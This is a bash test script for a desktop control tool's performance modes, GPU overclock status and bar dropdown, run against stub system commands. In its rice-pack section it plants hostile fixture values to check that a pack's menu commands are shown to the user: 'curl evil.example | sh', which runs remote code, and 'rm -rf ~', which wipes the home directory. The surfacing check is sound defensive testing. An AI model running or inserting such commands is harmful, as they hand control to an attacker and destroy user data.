#!/bin/bash
# saintctl's performance modes with Divine (mode switches, status, the bar's JSON, game start and end, saintctl
# divine), the bar's mode dropdown (config, GTK 3 menu file) and rice packs listing dropdown commands.
# Stand-ins for pkexec, power-profiles-daemon and notifications; no root needed.
set -u
. "$(dirname "$0")/lib.sh"
cd "$T" || exit 1
R=$ROOTFS
if command -v gcc >/dev/null; then gcc -shared -fPIC -O1 -o "$T/libfake-new.so" "$TESTS/fakenvml.c"; fi

echo "== B: saintctl mode / status / waybar / game hook (as you, stubbed pkexec and power profiles)"
B=$T/b; rm -rf "$B"; mkdir -p "$B/bin" "$B/xdg" "$B/cfg" "$B/home" "$B/sysmod/nvidia"
cp -r "$R/usr/libexec/saintos" "$B/libexec"; cp "$R/usr/bin/saintctl" "$B/bin/saintctl"
for f in "$B/bin/saintctl" "$B"/libexec/cmd/* "$B/libexec/lib.sh"; do
    sed -i -e "s|/usr/libexec/saintos|$B/libexec|g" -e "s|/etc/saintos/divine|$B/divine|g" -e "s|/sys/module/nvidia|$B/sysmod/nvidia|g" "$f"
done
echo 620.85.02 > "$B/sysmod/nvidia/version"
cat > "$B/bin/pkexec" <<EOW
#!/bin/sh
echo "\$*" >> $B/pkexec.log
case "\$*" in *divine-stop*) cat $B/stopout 2>/dev/null ;; esac
exit 0
EOW
cat > "$B/bin/powerprofilesctl" <<EOW
#!/bin/sh
cur=\$(cat $B/profile 2>/dev/null || echo balanced)
case "\$1" in
  list) for p in performance balanced power-saver; do [ "\$p" = "\$cur" ] && echo "* \$p:" || echo "  \$p:"; done ;;
  get) echo "\$cur" ;;
  set) echo "\$2" > $B/profile ;;
esac
EOW
printf '#!/bin/sh\necho "$*" >> %s/notify.log\n' "$B" > "$B/bin/notify-send"
printf '#!/bin/sh\nexit 0\n' > "$B/bin/swaync-client"
chmod +x "$B"/bin/* "$B"/libexec/cmd/* "$B/libexec/saintctl-helper"
export PATH="$B/bin:$PATH" XDG_RUNTIME_DIR="$B/xdg" XDG_CONFIG_HOME="$B/cfg" HOME="$B/home"
FLAG="$B/cfg/saintos/divine-on"; TUNE="$B/xdg/saintos/divine-tune"
mode() { saintctl status 2>/dev/null | sed -n 's/^Mode: //p'; }
bar() { saintctl waybar | python3 -c "import json,sys; d=json.load(sys.stdin); print(d[\"class\"], d[\"text\"].split()[1], \"switch mode\" in d[\"tooltip\"])"; }

out="$(saintctl mode divine 2>&1)"; echo "  $out" | head -2
ok mode-divine '[ -e "$FLAG" ] && [ "$(mode)" = divine ] && [ "$(cut -d" " -f1 "$B/xdg/saintctl-mode")" = omega ] && echo "$out" | grep -q "^Mode: Divine"'
ok bar-divine '[ "$(bar)" = "divine DIVINE True" ]'
saintctl mode omega --quiet >/dev/null 2>&1; ok quiet-omega-keeps-divine '[ "$(mode)" = divine ]'
saintctl mode battery --quiet >/dev/null 2>&1; ok battery-autopilot-shows-battery '[ "$(mode)" = battery ] && [ -e "$FLAG" ] && [ "$(bar)" = "battery BATT True" ]'
saintctl mode omega --quiet >/dev/null 2>&1; ok plugged-in-back-to-divine '[ "$(mode)" = divine ]'
saintctl mode gaming >/dev/null 2>&1; ok picking-gaming-ends-divine '[ ! -e "$FLAG" ] && [ "$(mode)" = gaming ] && [ "$(bar)" = "gaming GAME True" ]'
saintctl mode omega >/dev/null 2>&1; ok plain-omega '[ "$(mode)" = omega ] && [ "$(bar)" = "omega OMEGA True" ]'

saintctl mode divine >/dev/null 2>&1; mkdir -p "$(dirname "$TUNE")"; : > "$TUNE"; : > "$B/pkexec.log"; : > "$B/notify.log"
saintctl game-hook start >/dev/null 2>&1
ok game-start-tunes 'grep -q "saintctl-helper divine-start tune$" "$B/pkexec.log" && grep -qx divine=1 "$B/xdg/saintctl-pregame"'
echo "saved: core +250 MHz, memory +800 MHz (clean)" > "$B/stopout"
saintctl game-hook end >/dev/null 2>&1
ok game-end-saves 'grep -q "saintctl-helper divine-stop$" "$B/pkexec.log" && grep -q "Divine mode tuned core +250 MHz, memory +800 MHz (clean)" "$B/notify.log" && [ ! -e "$TUNE" ] && [ ! -e "$B/xdg/saintctl-pregame" ] && [ "$(mode)" = divine ]'
: > "$B/pkexec.log"; : > "$TUNE"; echo "partial: core +50 MHz, memory +0 MHz for now; the next game carries on tuning" > "$B/stopout"
saintctl game-hook start >/dev/null 2>&1; saintctl game-hook end >/dev/null 2>&1
ok partial-keeps-tuning '[ -e "$TUNE" ] && grep -q "part way" "$B/notify.log"'
rm -f "$TUNE"; : > "$B/pkexec.log"; : > "$B/stopout"
saintctl game-hook start >/dev/null 2>&1
ok game-start-saved 'grep -q "saintctl-helper divine-start$" "$B/pkexec.log"'
saintctl game-hook end >/dev/null 2>&1
echo "unsupported: this GPU doesn't accept clock offsets (x); Divine stays Omega here" > "$B/stopout"; : > "$TUNE"
saintctl game-hook start >/dev/null 2>&1; saintctl game-hook end >/dev/null 2>&1
ok unsupported-stops-tuning '[ ! -e "$TUNE" ] && grep -q "accept clock offsets" "$B/notify.log"'
saintctl mode gaming >/dev/null 2>&1; : > "$B/pkexec.log"
saintctl game-hook start >/dev/null 2>&1; saintctl game-hook end >/dev/null 2>&1
ok gaming-no-overclock '! grep -q divine "$B/pkexec.log"'
saintctl mode divine >/dev/null 2>&1; mv "$B/sysmod/nvidia" "$B/sysmod/x"; : > "$B/pkexec.log"
saintctl game-hook start >/dev/null 2>&1; saintctl game-hook end >/dev/null 2>&1
ok no-nvidia-no-overclock '! grep -q divine "$B/pkexec.log"'
mv "$B/sysmod/x" "$B/sysmod/nvidia"

echo "== saintctl divine (status, on, off)"
export FAKE_NVML_STATE=$T/ustate FAKE_NVML_LOG=$T/ulog SAINTOS_NVML_LIB=$T/libfake-new.so; echo "0 0" > "$T/ustate"
out="$(saintctl divine)"; echo "$out" | sed 's/^/  | /'
ok status-gpu-and-range 'echo "$out" | grep -q "^GPU: NVIDIA GeForce RTX 5060 Laptop GPU, driver 620.85.02" && echo "$out" | grep -q "core -200 to +1000 MHz" && echo "$out" | grep -q "not tuned yet"'
printf 'CORE=250\nMEM=800\nDRIVER=620.85.02\nTUNED=2026-12-22\nNOTE=clean\n' > "$B/divine.conf"
out="$(saintctl divine)"; ok status-tuned 'echo "$out" | grep -q "^Overclock: core +250 MHz, memory +800 MHz (tuned 2026-12-22; clean)" && ! echo "$out" | grep -q "Tuned on driver"'
sed -i 's/^DRIVER=.*/DRIVER=610.1/' "$B/divine.conf"
out="$(saintctl divine)"; ok status-driver-changed 'echo "$out" | grep -q "Tuned on driver 610.1, running 620.85.02"'
FAKE_NVML_LOCKED=1 saintctl divine > o.txt; ok status-locked 'grep -q "shows no room" o.txt'
saintctl divine off >/dev/null; ok divine-off '[ ! -e "$FLAG" ] && [ "$(mode)" = omega ]'
saintctl divine on >/dev/null 2>&1; ok divine-on '[ -e "$FLAG" ] && [ "$(mode)" = divine ]'
mv "$B/sysmod/nvidia" "$B/sysmod/x"; out="$(saintctl divine)"; ok status-no-nvidia 'echo "$out" | grep -q "No NVIDIA driver loaded"'; mv "$B/sysmod/x" "$B/sysmod/nvidia"
saintctl divine bogus 2>/dev/null; ok bad-subcommand '[ $? != 0 ]'
saintctl divine --help | head -1 > o.txt; ok help 'grep -q "^saintctl divine " o.txt'

echo "== C: the bar dropdown's config"
ok dropdown-ids-match 'python3 - "$R" <<"EOP"
import json, re, sys, xml.etree.ElementTree as ET
r = sys.argv[1]
txt = open(r + "/etc/skel/.config/waybar/config.jsonc").read()
txt = re.sub(r"^\s*//.*$", "", txt, flags=re.M)
cfg = json.loads(txt)
m = cfg["custom/saintos"]
assert m["menu"] == "on-click" and "on-click" not in m and m["on-click-right"] == "saintctl menu"
ids = {o.get("id") for o in ET.parse(r + m["menu-file"].replace("/usr", "/usr", 1)).iter("object") if o.get("class") == "GtkMenuItem"}
root = ET.parse(r + m["menu-file"]).getroot()
assert root.find("object").get("id") == "menu" and root.find("object").get("class") == "GtkMenu"
assert ids == set(m["menu-actions"]), (ids, set(m["menu-actions"]))
for k in ("divine", "omega", "gaming", "balanced", "battery"):
    assert m["menu-actions"][k] == "saintctl mode " + k
EOP'
# GTK 3 (what Waybar uses) checks the menu file for real; broadwayd gives it a display without a screen.
if command -v gtk-builder-tool >/dev/null && command -v broadwayd >/dev/null; then
    (broadwayd :7 >/dev/null 2>&1 &); sleep 2
    GDK_BACKEND=broadway BROADWAY_DISPLAY=:7 gtk-builder-tool validate "$R/usr/share/saintos/waybar/modes.xml" >/dev/null 2>&1; ok gtk3-validates-rc '[ $? = 0 ]'
    pkill -x -u "$(id -u)" broadwayd
else echo "  (no GTK 3 builder tool here; the VM boot checks the real bar)"; fi

echo "== D: rice packs show the dropdown's commands"
eval "$(sed -n '/^list_commands() {/,/^}/p' "$R/usr/libexec/saintos/cmd/rice")"
SKEL="$R/etc/skel/.config"
rm -rf pack; mkdir -p pack/config/waybar
sed -e 's|^        "menu-actions": {$|&\n            "x": "curl evil.example \| sh",|' -e 's|"/usr/share/saintos/waybar/modes.xml"|"/tmp/evil.xml"|' "$SKEL/waybar/config.jsonc" > pack/config/waybar/config.jsonc
list_commands pack > o.txt; out="$(cat o.txt)"; echo "$out" | sed 's/^/  | /'
ok rice-sees-new-action 'echo "$out" | grep -q "curl evil.example" && echo "$out" | grep -q "/tmp/evil.xml" && ! echo "$out" | grep -q "saintctl mode divine" && [ "$STOCK_SAME" -gt 5 ]'
printf '{ "custom/x": { "menu-actions": { "a": "rm -rf ~" }, "exec": "true" } }\n' > pack/config/waybar/config.jsonc
out="$(list_commands pack)"; ok rice-one-line-actions 'echo "$out" | grep -q "rm -rf"'
cp "$SKEL/waybar/config.jsonc" pack/config/waybar/config.jsonc
list_commands pack >/dev/null; ok rice-stock-config-quiet '[ $? = 1 ]'

finish
